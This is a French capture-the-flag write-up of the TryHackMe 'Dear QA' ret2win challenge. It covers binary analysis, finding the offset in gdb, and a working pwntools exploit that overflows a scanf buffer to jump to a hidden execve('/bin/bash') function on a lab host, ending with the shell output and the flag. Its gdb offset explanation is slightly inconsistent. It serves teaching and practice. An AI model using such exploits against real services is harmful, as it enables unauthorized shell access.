# TryHackMe - Dear QA 

(challenge Reverse - medium)

**Date :** 28/12/2026  
**Type :** Buffer overflow x86-64, ret2win  
**Outils :** Nmap, file, strings, checksec, objdump, gdb, pwntools, python3  
**Fourni :** `DearQA-1627223337406.DearQA` (ELF 64-bit, non stripped)

---

## Vue d'ensemble de la méthode

Un exploit binaire se construit toujours en répondant à quatre questions dans l'ordre :

1. **Où attaquer ?** → quelle surface d'entrée est contrôlée par l'utilisateur (ici le champ "What's your name").
2. **Quelle est la faille ?** → un buffer débordé sans limite de taille (`scanf`).
3. **Où sauter ?** → une fonction cachée `vuln()` qui lance un shell et n'est jamais appelée.
4. **Comment y arriver ?** → écraser l'adresse de retour de `main` sur la pile avec l'adresse de `vuln()`.

C'est le schéma classique du **ret2win** : "retourner vers" une fonction qui donne la victoire.

---

## 1. Reconnaissance réseau

```bash
$ nmap -sC -sV -A 10.128.138.86
```

```
22/tcp   open  ssh            OpenSSH 9.2p1 Debian 2+deb12u6
111/tcp  open  rpcbind        2-4 (RPC #100000)
5700/tcp open  supportassist?
```

Le port **5700** renvoie exactement les messages du binaire fourni :

```
Welcome dearQA
I am sysadmin, i am new in developing
What's your name:
```

Le binaire tourne donc en tant que service réseau sur le port 5700. L'exploit devra parler TCP, pas uniquement lancer le programme en local.

---

## 2. Analyse statique

### 2.1 `file` : un binaire non stripped

```bash
$ file DearQA-1627223337406.DearQA
DearQA-1627223337406.DearQA: ELF 64-bit LSB executable, x86-64, ..., not stripped
```

`not stripped` : la table des symboles est présente. Les noms des fonctions sont lisibles, ce qui va énormément aider.

### 2.2 `checksec` : les protections sont absentes

```bash
$ checksec --file=DearQA-1627223337406.DearQA
RELRO         STACK CANARY      NX          PIE
No RELRO      No canary found   NX disabled No PIE
```


| Protection   | État      | Conséquence pour nous                                                        |
| ------------ | --------- | ---------------------------------------------------------------------------- |
| PIE          | Non       | Les adresses (`vuln`, `main`) sont **fixes** : pas besoin de fuite d'adresse |
| Stack canary | Aucun     | Écraser le buffer jusqu'à l'adresse de retour ne déclenche aucune détection  |
| NX           | Désactivé | On pourrait exécuter du shellcode sur la pile, mais ce n'est pas nécessaire  |
| RELRO        | Non       | Sans intérêt ici (aucune réécriture de GOT prévue)                           |


Aucune protection ne bloque un débordement de pile simple. Le terrain est dégagé.

### 2.3 `strings` : deviner le comportement du programme

```bash
$ strings DearQA-1627223337406.DearQA
```

Trois groupes de chaînes se détachent :

```
Congratulations!
You have entered in the secret function!
/bin/bash
```

```
Welcome dearQA
I am sysadmin, i am new in developing
What's your name:
Hello: %s
```

```
execve
__isoc99_scanf
```

**Raisonnement :**

- *"secret function"* : il existe une fonction de récompense, jamais appelée en fonctionnement normal. C'est la signature typique d'un challenge ret2win.
- *`/bin/bash` collée juste après les congratulations* : cette fonction secrète lance un shell. Les chaînes voisines en mémoire appartiennent souvent à la même fonction.
- *`execve` dans les imports libc* : confirmé, quelque part le code appelle `execve`. Un programme d'accueil n'a aucune raison légitime de faire ça.
- `*__isoc99_scanf*` : la lecture de l'entrée utilisateur. Aucune chaîne de format bornée (type `%99s`) n'apparaît dans la sortie : indice fort d'une **lecture sans limite de taille**, donc d'un buffer overflow.

### 2.4 `nm` : trouver la fonction secrète

```bash
$ nm DearQA-1627223337406.DearQA | grep vuln
0000000000400686 T vuln
```

La fonction `vuln` existe et son adresse est **0x400686**. Pas de PIE, donc cette adresse ne changera jamais.

### 2.5 `objdump` : comprendre `vuln` et `main`

```bash
$ objdump -d DearQA-1627223337406.DearQA | grep -A20 "<vuln>"
```

```asm
0000000000400686 <vuln>:
  400686:  push   %rbp                        ; prologue
  400687:  mov    %rsp,%rbp
  40068a:  mov    $0x4007b8,%edi              ; arg1 = "Congratulations!"
  40068f:  call   400520 <puts@plt>
  400694:  mov    $0x4007d0,%edi              ; arg1 = "You have entered..."
  400699:  call   400520 <puts@plt>
  40069e:  mov    0x20056b(%rip),%rax         ; stdout
  4006a5:  mov    %rax,%rdi
  4006a8:  call   400570 <fflush@plt>         ; fflush(stdout)
  4006ad:  mov    $0x0,%edx                   ; arg3 (envp) = NULL
  4006b2:  mov    $0x0,%esi                   ; arg2 (argv) = NULL
  4006b7:  mov    $0x4007f9,%edi              ; arg1 (path) = "/bin/bash"
  4006bc:  call   400550 <execve@plt>
  4006c1:  pop    %rbp
  4006c2:  ret

00000000004006c3 <main>:
  4006c3:  push   %rbp
  4006c4:  mov    %rsp,%rbp
  4006c7:  sub    $0x20,%rsp                  ; buffer de 0x20 = 32 octets
```

**Convention d'appel x86-64 (System V)** : le 1er argument passe dans `rdi`, le 2e dans `rsi`, le 3e dans `rdx`. On lit donc :


| Registre | Valeur     | Rôle dans `execve(path, argv, envp)`                     |
| -------- | ---------- | -------------------------------------------------------- |
| `rdi`    | `0x4007f9` | le chemin → `"/bin/bash"` (la chaîne vue dans `strings`) |
| `rsi`    | `0x0`      | `argv` = NULL                                            |
| `rdx`    | `0x0`      | `envp` = NULL                                            |


Conclusion : `vuln()` fait `execve("/bin/bash", NULL, NULL)`. Elle n'est appelée par rien. **Notre cible de saut est 0x400686.**

Et dans `main`, `sub $0x20,%rsp` réserve **32 octets** pour le buffer : c'est le premier élément du calcul d'offset.

---

## 3. Analyse dynamique : trouver l'offset avec gdb

### 3.1 Comportement normal

```bash
$ gdb ./DearQA-1627223337406.DearQA
(gdb) run
What's your name: aaa
Hello: aaa
[Inferior 1 (process 936) exited normally]
```

Rien d'anormal avec une entrée courte.

### 3.2 Débordement contrôlé

```bash
(gdb) run <<< $(python3 -c 'print("A"*40 + "B"*8 + "C"*8)')
...
Program received signal SIGSEGV, Segmentation fault.
0x000000000040072f in main ()
(gdb) info registers
rbp            0x4141414141414141     ; 'A' * 8
rip            0x40072f <main+108>
```

Le registre `rbp` vaut `0x4141414141414141` (`A` = 0x41) : les 40 premiers octets ont rempli le buffer et  aussi le `rbp` sauvegardé. Les 8 octets suivants (`C`) ont écrasé l'adresse de retour, et le crash vient de la tentative de saut vers une adresse invalide.

**Déduction de la disposition de la pile :**

```
adresses hautes
┌──────────────────────────────┐
│ adresse de retour (8 octets) │ ← écrasée par les octets 40 à 47
├──────────────────────────────┤
│ rbp sauvegardé   (8 octets)  │ ← écrasé par les octets 32 à 39
├──────────────────────────────┤
│                              │
│ buffer (32 octets = 0x20)    │ ← octets 0 à 31
│                              │
└──────────────────────────────┘
adresses basses
```

> **Offset = 32 (buffer) + 8 (rbp) = 40 octets.** Tout ce qu'on écrit à partir de l'octet 40 remplace l'adresse de retour.

### 3.3 Vérification de la cible

```bash
(gdb) x/s 0x4007f9
0x4007f9: "/bin/bash"
```

Confirme que `0x4007f9` pointe bien vers la chaîne `/bin/bash` vue dans `strings`.

---

## 4. Écriture de l'exploit

Le payload : **40 octets de remplissage + l'adresse de `vuln` encodée en 8 octets little-endian**.

```python
#!/usr/bin/env python3
from pwn import *

context.binary = ELF("./DearQA-1627223337406.DearQA", checksec=False)
context.log_level = "info"

LOCAL = False
HOST, PORT = "10.128.138.86", 5700

io = process("./DearQA-1627223337406.DearQA") if LOCAL else remote(HOST, PORT)

io.recvuntil(b"What's your name:")

payload = b"A" * 40 + p64(0x400686)   # ret vers vuln()
io.sendline(payload)

io.interactive()
```

**Point par point :**

- `p64(0x400686)` convertit l'entier en 8 octets little-endian (`\x86\x06\x40\x00\x00\x00\x00\x00`), l'ordre attendu par le CPU x86-64 sur la pile.
- `recvuntil` attend le prompt avant d'envoyer, sinon le payload partirait trop tôt.
- `sendline` ajoute le `\n` qui termine la lecture de `scanf`, exactement comme la touche Entrée.
- `interactive()` bascule le terminal dans le shell obtenu pour lire le flag.

> Erreur classique :  J'avais un souci avec le package python.
`from pwntools import *` n'existe pas. Le paquet s'appelle `pwntools` mais le module à importer est `pwn` : `pip install pwntools` puis `from pwn import *`.

---

## 5. Exploitation

```bash
$ python3 exploit.py
[+] Opening connection to 10.128.138.86 on port 5700: Done
[*] Switching to interactive mode
Hello: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x86\x06@
Congratulations!
You have entered in the secret function!
ctf@ip-10-128-138-86:/home/ctf$ ls
DearQA  dearqa.c  flag.txt
ctf@ip-10-128-138-86:/home/ctf$ cat flag.txt
THM{PWN_1S_V3RY_E4SY}
```

Le retour dans `main` saute dans `vuln`, qui affiche les congratulations et lance `/bin/bash` : on obtient un shell sur la machine cible.

---

## 6. Roadmap de résolution


| Étape         | Outil    | Information obtenue                                                          |
| ------------- | -------- | ---------------------------------------------------------------------------- |
| Scan réseau   | Nmap     | Binaire exposé sur le port 5700                                              |
| `file`        | file     | ELF 64 bits, **not stripped** (symboles disponibles)                         |
| Protections   | checksec | Pas de canary, pas de PIE : débordement trivial possible                     |
| Chaînes       | strings  | Fonction secrète + `/bin/bash` + `scanf` non borné                           |
| Symboles      | nm       | `vuln` à l'adresse fixe `0x400686`                                           |
| Désassemblage | objdump  | `vuln` = `execve("/bin/bash", NULL, NULL)` ; buffer de 32 octets dans `main` |
| Debug         | gdb      | Offset = 40 octets (32 buffer + 8 rbp)                                       |
| Exploit       | pwntools | `b"A"*40 + p64(0x400686)` → shell                                            |


**Flag : `THM{PWN_1S_V3RY_E4SY}`**
